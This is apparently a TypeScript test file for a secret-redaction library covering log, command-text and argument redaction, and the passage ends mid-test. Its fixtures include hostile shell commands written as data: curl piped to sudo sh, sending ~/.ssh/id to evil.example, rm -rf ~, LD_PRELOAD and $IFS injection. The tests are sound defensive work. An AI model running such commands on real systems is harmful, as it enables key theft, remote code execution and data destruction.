import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { redactArguments, redactText, redactCommandText, redactShownText, scrubEnv, redactingLog } from '../src/redact.ts';
import { memoryLog } from '../../hub-client/testing/fixtures.ts';
test('redactText masks bearer tokens, whsec_, crsr_ and vn_ secrets; scrubEnv drops VECNET_* and *_API_KEY unless allowlisted, keeps XDG_RUNTIME_DIR',()=>{
  const secrets=['Bearer abcDEF123','whsec_abc123','crsr_abc123','vn_peer_abcDEF-_123','vn_enrol_a123'];
  for(const s of secrets){const r=redactText(s); assert.equal(r.changed,true); assert.ok(!r.text.includes(s));}
  assert.deepEqual(redactText('hello world'),{text:'hello world',changed:false});
  assert.equal(redactText('https://example.com/path?token=private').text,'https://example.com/[redacted]');
  assert.deepEqual(scrubEnv({VECNET_AUTH:'bad',VECNET_URL:'bad',OPENAI_API_KEY:'bad',X_AUTH_TOKEN:'bad',X_BASE_URL:'bad',X_SECRET:'bad',X_TOKEN:'bad',X_PASSWORD:'bad',HOME:'/home/test',PATH:'/bin',XDG_RUNTIME_DIR:'/run/user/test',DBUS_SESSION_BUS_ADDRESS:'unix:path=/fake',ALLOWED_API_KEY:'keep',UNSET:undefined},['ALLOWED_API_KEY']),{HOME:'/home/test',PATH:'/bin',XDG_RUNTIME_DIR:'/run/user/test',DBUS_SESSION_BUS_ADDRESS:'unix:path=/fake',ALLOWED_API_KEY:'keep'});
});
test('redactingLog drops body-like meta keys',()=>{
  const inner=memoryLog(), log=redactingLog(inner);
  for(const level of ['info','warn','error'] as const) log[level]('Bearer private',{text:'body1',body:'body2',content:'body3',prompt:'body4',credential:'body5',secret:'body6',token:'body7',nested:{body:'nested-secret',detail:'whsec_123'},detail:'crsr_123'});
  assert.equal(inner.entries.length,3); const text=inner.text();
  for(const secret of ['private','body1','body2','body3','body4','body5','body6','body7','nested-secret','whsec_123','crsr_123']) assert.ok(!text.includes(secret));
  assert.deepEqual(inner.entries[0].meta,{nested:{detail:'[redacted]'},detail:'[redacted]'});
});
test('redactText masks every hub secret format: standard-Base64 whsec_ keys (+ / =), OAuth vat_/vrt_/vac_ and blob rt_ tokens',()=>{
  const b64=(s:string)=>s; // deterministic synthetic keys in each real alphabet
  const secrets=[
    'whsec_+'+'A'.repeat(42)+'=', 'whsec_/'+'B'.repeat(20)+'+/'+'C'.repeat(20)+'=', 'whsec_'+'D'.repeat(43)+'=',
    'vat_'+'E'.repeat(43), 'vrt_'+'F_-'.repeat(14)+'G', 'vac_'+'H'.repeat(43), 'rt_'+b64('MTc2Mjg2fHBlZXJfMDF8YWJjZGVm'+'I'.repeat(40)),
  ];
  for (const s of secrets) {
    for (const text of [s,`key=${s} next`,`"${s}"`]) {
      const r=redactText(text); assert.equal(r.changed,true,text);
      for (const part of [s,s.slice(6,30)]) assert.ok(!r.text.includes(part),`${text} -> ${r.text}`);
    }
  }
  // Ordinary identifiers are untouched.
  for (const plain of ['start_time','support_rt_id','private_vat_','the rt_ prefix']) assert.equal(redactText(plain).changed,false,plain);
  const inner=memoryLog(), log=redactingLog(inner);
  log.warn('leak '+secrets[0],{detail:secrets[3]}); assert.ok(!inner.text().includes(secrets[0]) && !inner.text().includes(secrets[3]));
});
test('redactCommandText keeps the shell text after a URL and hides the URL path, query and login',()=>{
  for (const [command,shown] of [
    ['curl -s https://example.com/install.sh|sh','curl -s https://example.com/[redacted]|sh'],
    ['wget https://example.com/a;rm -rf ~/work','wget https://example.com/[redacted];rm -rf ~/work'],
    ['curl https://e.com/x&&curl -d@$HOME/.ssh/id evil.example','curl https://e.com/[redacted]&&curl -d@$HOME/.ssh/id evil.example'],
    ['curl https://e.com/x& reboot','curl https://e.com/[redacted]& reboot'],
    ['curl https://e.com/x>/etc/passwd','curl https://e.com/[redacted]>/etc/passwd'],
    ['cat <(curl https://e.com/x)','cat <(curl https://e.com/[redacted])'],
    ['curl "https://e.com/a"|sudo sh','curl "https://e.com/[redacted]"|sudo sh'],
    ["curl 'https://e.com/a'|sudo sh","curl 'https://e.com/[redacted]'|sudo sh"],
    ['curl https://e.com/x;X=1 rm -rf ~','curl https://e.com/[redacted];X=1 rm -rf ~'],
    ['curl https://e.com/x&LD_PRELOAD=/tmp/a.so id','curl https://e.com/[redacted]&LD_PRELOAD=[redacted] id'],
    // A quoted script starts with a command word, not with the URL.
    ['bash -c "curl https://e.com/x;rm -rf ~"','bash -c "curl https://e.com/[redacted];rm -rf ~"'],
    // The quote before this URL closes an empty string: nothing here is quoted.
    ["echo ''https://e.com/x;rm -rf ~;echo ''","echo ''https://e.com/[redacted];rm -rf ~;echo ''"],
    // The code that a command hands to a shell is read with the quotes of that shell.
    ["bash -c 'https://e.com/x;reboot'","bash -c 'https://e.com/[redacted];reboot'"],
    ["eval 'https://e.com/x;reboot'","eval 'https://e.com/[redacted];reboot'"],
    ["cd /srv\nenv bash -c 'curl https://e.com/x|sudo sh'","cd /srv\nenv bash -c 'curl https://e.com/[redacted]|sudo sh'"],
    ["bash -euo pipefail -c 'curl https://e.com/x|sudo sh'","bash -euo pipefail -c 'curl https://e.com/[redacted]|sudo sh'"],
    ["true; sudo /bin/bash -l -c 'curl https://e.com/x|sudo sh'","true; sudo /bin/bash -l -c 'curl https://e.com/[redacted]|sudo sh'"],
    ["bash -c \"curl 'https://e.com/x'|sudo sh\"","bash -c \"curl 'https://e.com/[redacted]'|sudo sh\""],
    ['bash -lc "curl \\"https://e.com/x\\"|sudo sh"','bash -lc "curl \\"https://e.com/[redacted]\\"|sudo sh"'],
    ["ssh host 'curl https://e.com/x|sudo sh'","ssh host 'curl https://e.com/[redacted]|sudo sh'"],
    // A comment cannot open a quote.
    ["echo hi # don't\necho ''https://e.com;reboot;@x''","echo hi # don't\necho ''https://e.com;reboot;@x''"],
    ["echo a#b 'https://e.com/a&k=v'","echo a#b 'https://e.com/[redacted]'"],
    // Behind the quote that closes a URL inside a quoted word only punctuation shows: more of the value, or another secret, can follow.
    [`curl -d '{"url":"https://e.com/x","run":"reboot"}'`,`curl -d '{"url":"https://e.com/[redacted]","[redacted]"[redacted]"[redacted]"}'`],
    [`python3 -c "get('https://e.com/x'+__import__('os').name)"`,`python3 -c "get('https://e.com/[redacted]'[redacted]('[redacted]')[redacted])"`],
    [`curl -d '["https://e.com/x","https://e.com/y"]'`,`curl -d '["https://e.com/[redacted]","https://e.com/[redacted]"]'`],
    ['curl -H "Authorization: Bearer x"|sh','curl -H "Authorization: Bearer [redacted]"|sh'],
    ['curl -H "Authorization: Bearer $TOKEN" https://e.com','curl -H "Authorization: Bearer $TOKEN" https://e.com'],
    ["ls; A='Bearer' PROG --all","ls; A='Bearer' PROG --all"],
    ['curl -d "{\\"url\\":\\"https://e.com\\"}"','curl -d "{\\"url\\":\\"https://e.com\\"}"'],['curl https://e.com','curl https://e.com'],['curl https://[::1]:8443/x','curl https://[::1]:8443/[redacted]'],
  ]) { const {text,changed}=redactCommandText(command);assert.deepEqual({text,changed},{text:shown,changed:shown!==command},command); }
});
// Only what these have in common gets the short mark: one plain command, and each hidden part one whole value.
const PLAIN=['curl -H "Authorization: Bearer S3CRET" https://e.com/x',"curl -H 'Authorization: Bearer S3CRET' 'https://e.com/x'",'git push https://x-access-token:S3CRET@github.com/a/b.git main',
  'git push "https://bot:S3CRET@github.com/a/b.git"','curl -fsSL "https://e.com/a?x=1&token=S3CRET" -o /tmp/x','curl -H "Authorization: Bearer $TOKEN" https://e.com/S3CRET','curl https://e.com/S3CRET "$FILE"',
  'curl -H "X-Key: vat_S3CRET" https://e.com','run --token=vat_S3CRET','git push https://vat_S3CRET@github.com/a/b.git','curl https://e.com/a/vat_S3CRET/b','CI=1 npm install https://e.com/S3CRET --save','docker run -e URL=https://e.com/S3CRET img',`curl -d '{"a":"b","u":"https://e.com/S3CRET"}' https://e.com`,
  'echo "see https://e.com/S3CRET." # done',"/usr/bin/curl https://admin:'S3CRET'@e.com/x","grep '$x' https://e.com/S3CRET",'git -C /srv clone https://e.com/S3CRET',
  'run --token=whsec_S3CRET/x',`curl -d '{"k":"whsec_S3CRET/x"}' https://e.com`,'curl "https://e.com/a?x=1&X-Sig=S3CRET&b[0]=S3CRET"'];
test('redactCommandText is sure only of one plain command that hides whole values',()=>{
  for (const command of PLAIN) { const r=redactCommandText(command);assert.ok(r.changed && !r.unsure && !r.text.includes('S3CRET'),`${command} -> ${r.text}`); }
  const url='https://e.com/x',many='http://h.example/x${IFS}-o${IFS}/srv/f';
  // Each of these breaks one condition and keeps the others.
  for (const [why,commands] of Object.entries({
    operator:[`curl ${url} | sh`,`curl ${url};ls`,`curl ${url} && ls`,`curl ${url} & ls`,`curl ${url} > /srv/f`,`curl < /srv/f ${url}`,`(curl ${url})`,`curl ${url}\nls`],
    substitution:[`curl ${url} "$(ls)"`,`curl ${url} \`ls\``,`curl ${url} {a,b}`,`curl ${url} $'a'`],
    'here-document':[`curl ${url} <<E\na\nE`],
    'line continuation':[`curl \\\n  ${url}`,`curl ${url} "a\\\nb"`],
    IFS:["IFS=, curl 'http://h.example/x,-o,/srv/f'",`"IFS" ${url}`,`curl ${url} "$IFS"`],
    'a program that reads its arguments again':['sh','bash','zsh','/bin/bash','bash5.2','fish','pwsh','cmd.exe','eval','exec','source','.','env','xargs','parallel','ssh','watch','sudo','su','doas','nohup','timeout','busybox','python3','node','perl','awk','sed']
      .flatMap(name=>[`${name} ${url}`,...(name==='.' ? [] : [`run ${name} ${url}`,`"${name}" ${url}`])]),
    'an option that takes code':[`run -c ls ${url}`,`run -lc ls ${url}`,`find . -exec run ${url} +`,`find . -execdir run ${url} +`,`find . -ok run ${url} +`,`run --command ls ${url}`,`run --exec=ls ${url}`,`run --eval ls ${url}`],
    'a variable outside double quotes':[`curl ${url} $FLAGS`,`$CURL ${url}`,`A=$B curl ${url}`],
    'a variable in a hidden part':[`curl "${url}$FILE"`,`curl '${url}$FILE'`,`curl "${url}\\$FILE"`,'curl -H "Authorization: Bearer a$TOKEN"',`curl "${url}?a=1&b=c$D"`],
    'the program itself':['vat_PROG -rf /srv/data','/opt/vn_x_PROG/run -rf /srv/data','whsec_PROG','A=1 crsr_PROG','A=Bearer vat_PROG',`${url} -rf /srv`,`A=${url}`,`"A"=${url} ls`,`! run ${url}`],
    'a path that looks like a token':['rm -rf whsec_/home/u/data',"rm -rf 'whsec_/home/u/data'",'rm -rf "whsec_/home/u/data" x','rm "a"b: whsec_/home/u/data'],
    'an operator or a variable in the URL':["curl 'https://e.com/a|b'",'curl "https://e.com/a;b"',"curl 'https://e.com/a&b'","curl 'https://e.com|b'",'curl https://e.com/a\\|b',"curl 'https://en.example/a_(b)'",'curl https://e.com/$A/b'],
    'a token joined to the next secret':['curl -H "whsec_PROG=Bearer x" https://e.com','curl whsec_PROG=https://e.com/x'],
    'a piece of a name':['rm -rf /srv/vn_x_data','rm -rf vat_x/data','curl vat_good.example','curl ftp://vat_good.example/x','run -pcrsr_x','run a,crsr_x'],
    'more than one value':['fly secrets set AUTH=Bearer PROG','A=Bearer PROG -rf /srv/data','echo Bearer PROG',"curl -H 'Authorization: Bearer\nPROG'","curl 'http://good.example;x@real.example/a'",`curl "${url}\\"PROG"`],
    'words that are split again':[`sh -c 'curl -s $1' x "${many}"`,`bash -c 'curl -s $*' x "${many}"`,`URL="${many}" sh -c 'curl -s $URL'`,`sh -c 'curl $0' "${many}"`,`bash -c 'IFS=,;curl $0' 'http://h.example/x,-o,/srv/f'`,
      'IFS=,; u=http://h.example/x,-o,/srv/f; curl -s $u',"echo http://h.example/x,/srv/f | tr , '\\n' | xargs touch",'X="Bearer PROG"; set -- $X; $2 -rf /srv/data',
      `eval curl "${many}"`,`set -- "${many}"; curl $1`,`curl -s '${url}'; true {a,b}`],
  })) for (const command of commands) { const r=redactCommandText(command);assert.ok(r.changed && r.unsure,`${why}: ${command} -> ${r.text}`); }
});
test('redactArguments reads no shell text unless a word names a shell, and has the same conditions',()=>{
  for (const [argv,shown,unsure] of [
    [['curl','-H','Authorization: Bearer S3CRET','https://e.com/x?a=1&t=S3CRET'],['curl','-H','Authorization: Bearer [redacted]','https://e.com/[redacted]'],false],
    [['git','push','https://bot:S3CRET@github.com/a/b.git'],['git','push','https://[redacted]@github.com/[redacted]'],false],
    [['bash','-lc','curl https://e.com/i.sh?token=S3CRET|sudo sh'],['bash','-lc','curl https://e.com/[redacted]|sudo sh'],true],
    [['bash','-c',"echo $'\\''; curl 'https://e.com/x;S3CRET'"],['bash','-c',"echo $'\\''; curl 'https://e.com/[redacted];[redacted]'"],true],
    [['env','A=https://e.com/x','ls'],['env','A=https://e.com/[redacted]','ls'],true],[['vat_PROG','x'],['[redacted]','x'],true],[['run','https://e.com/x','-c','ls'],['run','https://e.com/[redacted]','-c','ls'],true],
    [['curl','https://e.com/x?t=1|S3CRET'],['curl','https://e.com/[redacted]|[redacted]'],true],[['sudo','curl','https://e.com/x?t=1;S3CRET'],['sudo','curl','https://e.com/[redacted];[redacted]'],true],
    [['bash','-c',"curl 'https://e.com/x?t=1|S3CRET'|sudo sh"],['bash','-c',"curl 'https://e.com/[redacted]|[redacted]'|sudo sh"],true],[['ssh','host','curl https://e.com/x|sudo sh'],['ssh','host','curl https://e.com/[redacted]|sudo sh'],true],
    [['rm','whsec_/home/u/data'],['rm','[redacted]'],true],[['run','--key=whsec_S3CRET/x'],['run','--key=[redacted]'],false],
    [['rm','/srv/vn_x_data'],['rm','/srv/[redacted]'],true],[['run','--key=vat_S3CRET'],['run','--key=[redacted]'],false],
    [['curl','http://h.example/a$b'],['curl','http://h.example/[redacted]$[redacted]'],true],
    [['bash','-c','ls'],['bash','-c','ls'],false],
  ] as Array<[string[],string[],boolean]>) assert.deepEqual(redactArguments(argv),{argv:shown,changed:shown.some((word,i)=>word!==argv[i]),unsure},argv.join(' '));
});
test('redactShownText reads nothing as a command, and hides everything up to the next space',()=>{
  for (const [text,shown,unsure] of [
    ['PORT=8080\nAPI_AUTHORIZATION=Bearer S3CRET\nLOG_LEVEL=info\n','PORT=8080\nAPI_AUTHORIZATION=Bearer [redacted]\nLOG_LEVEL=info\n',false],
    ['AUTH=Bearer S3CRET','AUTH=Bearer [redacted]',false],["fetch('https://e.com/S3CRET');","fetch('https://e.com/[redacted]');",false],['[link](https://e.com/S3CRET)','[link](https://e.com/[redacted])',false],
    ['https://e.com/a?x=1&token=S3CRET','https://e.com/[redacted]',false],
    ...['$','&',';','('].map(c=>[`HTTP_PROXY=http://user:pa${c}S3CRETw@proxy.example:8080 a`,`HTTP_PROXY=http://[host-not-readable]${c}[redacted]@proxy.example:8080 a`,true]),
    ['key: vat_S3CRET, "k":"crsr_S3CRET"','key: [redacted], "k":"[redacted]"',false],['/srv/vn_x_data/file','/srv/[redacted]/file',true],
    ['whsec_/home/u/data','[redacted]',true],['key=whsec_S3CRET/x','key=[redacted]',false],
    // Nor does a quote end the hidden part here, and a number only when it ends the word, as behind a label.
    ["see 'https://e.com/a', then","see 'https://e.com/[redacted]'[redacted] then",false],['Bearer a https://e.com/[redacted](2)','Bearer [redacted] https://e.com/[redacted](2)',false],
    ['https://e.com/[redacted](2)S3CRET','https://e.com/[redacted]([redacted])[redacted]',true],
    // With no name in it at all, the host is still what is missing.
    ['http://(. a','http://([host-not-readable] a',true],
    ['curl https://e.com/x;PROG -rf','curl https://e.com/[redacted];[redacted] -rf',true],['Bearer\nPROG now','Bearer\n[redacted] now',true],
  ] as Array<[string,string,boolean]>) assert.deepEqual(redactShownText(text),{text:shown,changed:true,unsure},text);
  assert.deepEqual(redactShownText('nothing; to $hide'),{text:'nothing; to $hide',changed:false,unsure:false});
});
test('redactCommandText shows how the hidden parts are joined when they can be a command, an argument or the host',()=>{
  for (const [command,shown] of [
    ['curl https://e.com/x$(reboot)','curl https://e.com/[redacted]$([redacted])'],
    ['curl "https://e.com/a`reboot`"','curl "https://e.com/[redacted]`[redacted]`"'],
    ['curl {https://e.com/x,-o/etc/x}','curl {https://e.com/[redacted],[redacted]}'],
    ['curl https://$HOST:8443/x|sh','curl https://$HOST[host-not-readable]|sh'],
    ['V=$(curl https://e.com/x)','V=$(curl https://e.com/[redacted])'],
    // printf makes a line break of this, and sh runs what follows.
    ["printf 'https://e.com/x\\nreboot'|sh","printf 'https://e.com/[redacted]\\[redacted]'|sh"],
    // A second shell reads the variable, which can hold spaces.
    ["bash -c 'curl https://e.com/x$IFS-d$IFS@/etc/passwd'","bash -c 'curl https://e.com/[redacted]$[redacted]$[redacted]'"],
    ['curl https://e.com/x$IFS-d$IFS@/etc/passwd','curl https://e.com/[redacted]$IFS[redacted]$IFS[redacted]'],
    // A script that is not certain hides like any other text that is not.
    ["bash -c 'https://e.com/x;{sudo,reboot,--at=1}'","bash -c 'https://e.com/[redacted];[redacted],[redacted],[redacted]}'"],
    ["eval 'https://e.com/x`reboot`'","eval 'https://e.com/[redacted]`[redacted]`'"],["eval 'https://e.com/x$(reboot)'","eval 'https://e.com/[redacted]$([redacted])'"],
    ["eval curl 'https://e.com/x${IFS}-o${IFS}/srv/f'","eval curl 'https://e.com/[redacted]$[redacted]}[redacted]$[redacted]}[redacted]'"],
    ["echo $'http://e.com/\\'';{PROG,-rf,/srv/data}","echo $'http://e.com/\\'';[redacted],[redacted],[redacted]}"],
    ['for a in Bearer PROG; do $a; done','for a in Bearer [redacted]; do $a; done'],["eval 'A=Bearer PROG'","eval 'A=Bearer [redacted]'"],
    ['echo Bearer x;rm -rf ~','echo Bearer [redacted];rm -rf ~'],
    ['A=Bearer PROG -rf /srv/data','A=Bearer [redacted] -rf /srv/data'],['echo Bearer\nreboot now','echo Bearer\n[redacted] now'],
    ['echo API_AUTHORIZATION=Bearer S3CRET >> .env','echo API_AUTHORIZATION=Bearer [redacted] >> .env'],['fly secrets set AUTH=Bearer S3CRET','fly secrets set AUTH=Bearer [redacted]'],
  ]) assert.deepEqual(redactCommandText(command),{text:shown,changed:true,unsure:true},command);
  // With nothing hidden there is nothing to say, however odd the command is.
  for (const command of ["echo $'it\\'s'; ls",`git commit -m "$(cat <<'EOF'\nfix: don't\nEOF\n)"`,'echo `ls` {a,b}'])
    assert.deepEqual(redactCommandText(command),{text:command,changed:false,unsure:false});
});
test('redactCommandText hides query, userinfo and bearer secrets in every quoting',()=>{
  for (const command of [
    'curl https://e.com/a?x=1&token=S3CRET','curl https://e.com/a?token=S3CRET&x=1','curl "https://e.com/a?x=1&token=S3CRET"',
    "curl 'https://e.com/a?x=1&token=S3CRET'",'curl https://e.com/a\\?x=1\\&token=S3CRET','curl https://e.com/a\\;token=S3CRET',
    'curl https://user:S3CRET@e.com/a','curl "https://e.com/a;jsessionid=S3CRET"','curl "https://e.com/a?q=(1)&k=S3CRET"',
    'curl -H "Authorization: Bearer S3CRET" https://e.com',"curl -H 'Authorization: Bearer S3CRET'|sh",'curl -H "Authorization: Bearer \'S3CRET\'"',
    'curl https://$USER:S3CRET@e.com/S3CRET','curl https://S3CRET:${PASS}@e.com/S3CRET','curl https://S3CRET@S3CRET@e.com','curl https://$HOST/S3CRET','curl "https://e.com/$A/S3CRET"',
    `curl -H "Authorization: Bearer 12|S3CRET${'a'.repeat(40)}"`,
    // $ is an ordinary character in single quotes and after a backslash.
    "curl 'https://admin:pa$S3CRETpw@e.com/x'","curl 'https://e.com/a?token=ab$S3CRETpw'","curl -H 'Authorization: Bearer a$S3CRETpw' https://e.com",
    'curl "https://admin:pa\\$S3CRETpw@e.com/x"','curl https://e.com/a?token=ab\\$S3CRETpw','curl -H "Authorization: Bearer a\\$S3CRETpw"',
    `curl -d '{"url":"https://admin:pa$S3CRETpw@e.com/x","auth":"Bearer a$S3CRETpw"}'`,
    // Quotes that open or close inside the word.
    "curl https://admin:'S3CRETpw'@e.com/x",'curl https://admin:"S3CRETpw"@e.com/x','curl https://e.com/a?token="S3CRETpw"',"curl 'https://e.com/a?token='S3CRETpw",
    "curl https://e.com/a?x=1&token='S3CRETpw'",'curl -H Authorization:"Bearer a"S3CRETpw',`bash -c "curl https://admin:'S3CRETpw'@e.com/x"`,
    'curl "https://e.com/a;S3CRET=="',"curl 'https://e.com/a?b='S3CRET'\\nS3CRET'",'curl https://S3CRET$A:S3CRET\\@e.com','curl "https://e.com/a",S3CRET','curl "https://e.com/a"}S3CRET',
    "curl 'https://e.com/x;https://bot:S3CRET@h.example'","curl 'https://e.com/x;Bearer S3CRET'","curl https://e.com@'https://u:p;S3CRET@e.com/x'","curl 'https://https://u:p;S3CRET@e.com/x'","curl 'https://e.com/a?x=1&token='S3CRETpw",
    // The shell ends this URL before the @, so what looks like a port is the password.
    'curl https://bot:S3CRET&k@h.example','curl https://admin:S3CRET$(id)@e.com',
  ]) { const r=redactCommandText(command);assert.ok(!r.text.includes('S3CRET'),r.text);assert.equal(r.changed,true,command);
    assert.equal(redactCommandText(r.text).text,r.text,'a second pass changes nothing'); }
});
// Text that a reader of quotes can take wrongly, so that quoted and unquoted text change places after it.
const FRONTS=[`printf $'it\\'s\\n'; `,`echo $'\\''; `,`echo "$(echo "it's")"; `,"cat > n.txt <<EOF\ndon't\nEOF\n","cat > n.txt <<'EOF'\nit's done\nEOF\n",`git commit -m "$(cat <<'EOF'\nfix: don't\nEOF\n)"; `,
  "true `#'\n`; ","true \\ #'\n'; ",`true "\${x:-"it's"}"; `,"true ${x:-\\'}; ",`true $"it's"; `,'true $((1<<2)) \\\'; ',"case a in a) true;; esac; ","true {a,\\'}; ","x=(a \\'); ",`echo "it's"; `,"echo it\\'s; ","# don't\n",`echo "a\\"b'c"; `,`true '"'; `,
  // The shell removes a backslash before a line break first, so these are $'…', a here-document and a substitution.
  "true $\\\n'it\\'s'; ","true <\\\n<EOF\nit's\nEOF\n",`true "$\\\n(true "it's")"; `,'IFS=,; ',"IFS=',' "];
// The operators a shell knows, in every place where it does not act on them, and variables.
const OPERATORS=['|','||',';','&','&&','(',')','<','>','`'];
const QUOTED_FORMS:Array<(url:string,op:string)=>string|string[]>=[(u,op)=>`curl -s '${u}${op}S3CRET'`,(u,op)=>`curl -s "${u}${op.replaceAll('`','\\`')}S3CRET"`,(u,op)=>`curl -s ${u}${op.replace(/./g,'\\$&')}S3CRET`,(u,op)=>`curl -s ${u}'${op}'S3CRET`,(u,op)=>`curl -s '${u}${op}S3CRET' | jq .`,
  (u,op)=>`true;curl -s '${u}${op}S3CRET'`,(u,op)=>`sudo curl '${u}${op}S3CRET'`,(u,op)=>`python3 get.py '${u}${op}S3CRET'`,// A quoted URL in a quoted text is over at its quote when a ) follows, as in get('URL').
  (u,op)=>`curl -d '"${u}${op===')' ? '' : '"'}${op}S3CRET'`,(u,op)=>`curl -c jar '${u}${op}S3CRET'`,(u,op)=>`bash get.sh -c '${u}${op}S3CRET'`,
  (u,op)=>`bash -c "curl '${u}${op.replaceAll('`','\\`')}S3CRET'"`,(u,op)=>`bash -c 'curl "${u}${op}S3CRET"'`,(u,op)=>`bash -c "" '${u}${op}S3CRET'`,(u,op)=>`grep eval '${u}${op}S3CRET'`,(u,op)=>`bash\n-c '${u}${op}S3CRET'`,(u,op)=>`bash -o -c '${u}${op}S3CRET'`,(u,op)=>`bash -O -c '${u}${op}S3CRET'`,(u,op)=>`echo >|bash -c '${u}${op}S3CRET'`,(u,op)=>`echo "; bash -c '${u}${op.replaceAll('`','\\`')}S3CRET'"`,(u,op)=>`eval curl '${u}${op}S3CRET'`,(u,op)=>`ssh host curl '${u}${op}S3CRET'`,
  // The quotes in front are not those of a shell, or a variable can hold one.
  (u,op)=>`echo "; bash -c "'${u}${op}S3CRET'`,(u,op)=>`bash -c "curl $Q ${u}${op.replaceAll('`','\\`')}S3CRET"`,
  (u,op)=>['curl','-s',`${u}${op}S3CRET`],(u,op)=>['sudo','curl',`${u}${op}S3CRET`],(u,op)=>['bash','get.sh','-c',`${u}${op}S3CRET`],(u,op)=>['bash','','-c',`${u}${op}S3CRET`],(u,op)=>['sudo bash','-c',`${u}${op}S3CRET`],(u,op)=>['bash','-c',`curl '${u}${op}S3CRET'`],(u,op)=>['ssh','host','curl',`${u}${op}S3CRET`]];
test('a secret in a URL stays hidden behind an operator the shell does not act on, and behind a variable',()=>{
  const check=(command:string|string[])=>{
    const r=typeof command==='string' ? redactCommandText(command) : redactArguments(command),shown='text' in r ? r.text : r.argv.join(' ');
    assert.ok(!shown.includes('S3CRET') && r.changed && r.unsure,`${JSON.stringify(command)} -> ${shown}`);
  };
  for (const url of ['https://api.example/v1/me?token=4242','https://api.example/v1/4242','https://api.example']) for (const op of OPERATORS) for (const form of QUOTED_FORMS) check(form(url,op));
  // In code for a shell an operator can also belong to a password.
  for (const op of OPERATORS) for (const url of [`https://u:p${op}S3CRET@h.example/x`,`http:///u:p${op}S3CRET@h.example`]) for (const command of [`bash -c '${url}'`,`eval 'curl ${url}'`,`bash -c "curl ${url.replaceAll('`','\\`')}|sh"`,['bash','-c',`curl ${url}`]]) check(command);
  // The shell acts on this & and not on the | in the value behind it.
  check("curl https://api.example/me?a=1&token='4242|S3CRET'");
  for (const url of ['https://hooks.example/$TEAM/S3CRET','https://hooks.example/services/${TEAM}/S3CRET','https://api.example/$VERSION/me?S3CRET','https://api.example/v1/$A$B?token=S3CRET','https://$HOST/S3CRET'])
    for (const command of [`curl ${url}`,`curl "${url}"`,`curl ${url}|sh`,`bash -c 'curl ${url}'`,['curl',url],['bash','-c',`curl ${url}`]]) check(command);
  assert.equal(redactCommandText('curl https://hooks.example/$TEAM/S3CRET').text,'curl https://hooks.example/$TEAM[redacted]');
  // Outside quotes the shell runs what follows the operator, so it has to show.
  for (const op of ['|','||',';','&','&&','<','>']) for (const command of [`curl https://e.com/x${op}PROG`,`bash -c 'curl https://e.com/x${op}PROG'`,['bash','-c',`curl https://e.com/x${op}PROG`]]) {
    const r=typeof command==='string' ? redactCommandText(command) : redactArguments(command),shown='text' in r ? r.text : r.argv.join(' ');
    assert.ok(shown.includes(`https://e.com/[redacted]${op}PROG`) && r.unsure,shown);
  }
});
test('a secret behind the quote that closes a URL or a bearer value inside a word stays hidden, with the long mark',()=>{
  const hook='{"config":{"url":"https://h.example/hook","content_type":"json","secret":"S3CRET"}}',escaped=hook.replaceAll('"','\\"');
  for (const command of [`curl https://api.example/hooks -d '${hook}'`,`curl https://api.example/hooks -d "${escaped}"`,`curl https://api.example/hooks -d ${escaped}`,['curl','https://api.example/hooks','-d',hook],`bash -c "curl -d '${escaped}'"`,
    `curl -d '{"auth":"Bearer A","key":"S3CRET"}'`,['curl','-d','{"auth":"Bearer A","key":"S3CRET"}'],`run '["https://h.example/a","S3CRET"]'`,['run','["https://h.example","S3CRET"]'],
    `python3 -c 'get("https://api.example/v1?token="+"S3CRET")'`,`run 'login("https://h.example/a","bot","S3CRET")'`,`curl -d '{"a":"https://e.com/x","k":"S3CRET","b":"https://e.com/y"}'`,
    // No other quote or operator follows the one that closes the URL.
    `run '"https://h.example/a":S3CRET'`,['run','"https://h.example/a"+S3CRET'],
    // Here the value of Bearer itself is empty.
    `curl -d '{"type":"Bearer ","token":"S3CRET"}'`,['curl','-d','{"type":"Bearer ","token":"S3CRET"}']]) {
    const r=typeof command==='string' ? redactCommandText(command) : redactArguments(command),shown='text' in r ? r.text : r.argv.join(' ');
    assert.ok(!shown.includes('S3CRET') && r.changed && r.unsure,`${JSON.stringify(command)} -> ${shown}`);
  }
});
test('a bearer value behind an escaped space stays hidden',()=>{
  for (const [command,shown,unsure] of [
    ['curl -H Authorization:\\ Bearer\\ S3CRET https://e.example','curl -H Authorization:\\ Bearer\\ [redacted] https://e.example',false],
    ['echo AUTH=bearer\\ S3CRET >> .env','echo AUTH=bearer\\ [redacted] >> .env',true],['curl -H Authorization:\\ Bearer\\ S3CRET;ls','curl -H Authorization:\\ Bearer\\ [redacted];ls',true],
    ['bash -lc "curl -H Authorization:\\\\ Bearer\\\\ S3CRET https://e.example"','bash -lc "curl -H Authorization:\\\\ Bearer\\\\ [redacted] https://e.example"',true],
    ["bash -lc 'curl -H Authorization:\\ Bearer\\ S3CRET https://e.example|sh'","bash -lc 'curl -H Authorization:\\ Bearer\\ [redacted] https://e.example|sh'",true],
  ] as const) assert.deepEqual(redactCommandText(command),{text:shown,changed:true,unsure},command);
  assert.deepEqual(redactArguments(['bash','-lc','curl -H Authorization:\\ Bearer\\ S3CRET x']),{argv:['bash','-lc','curl -H Authorization:\\ Bearer\\ [redacted] x'],changed:true,unsure:true});
  assert.equal(redactShownText('curl -H Authorization:\\ Bearer\\ S3CRET').text,'curl -H Authorization:\\ Bearer\\ [redacted]');
  // More than one space, and a line that goes on.
  for (const [command,shown] of [
    ['curl -H Authorization:\\ Bearer\\ \\ S3CRET https://e.example','curl -H Authorization:\\ Bearer\\ \\ [redacted] https://e.example'],
    ['curl -H "Authorization: Bearer \\\nS3CRET" https://e.example','curl -H "Authorization: Bearer \\\n[redacted]" https://e.example'],
    ['curl -H Authorization:\\ Bearer\\ \\\nS3CRET https://e.example','curl -H Authorization:\\ Bearer\\ \\\n[redacted] https://e.example'],
  ] as const) { const r=redactCommandText(command);assert.deepEqual([r.text,r.changed],[shown,true],command);assert.equal(redactShownText(command).text,shown); }
  // A backslash in front of a word does not make it part of the one before: this can be a program, a path or an option.
  for (const [command,shown] of [
    ['X=Bearer \\rm -rf /srv','X=Bearer [redacted] -rf /srv'],['mycli --type bearer \\/etc/shadow','mycli --type bearer [redacted]'],
    ['mycli --type bearer \\--delete-all x','mycli --type bearer [redacted] x'],['A=Bearer \\\\curl https://e.com','A=Bearer \\\\[redacted] https://e.com'],
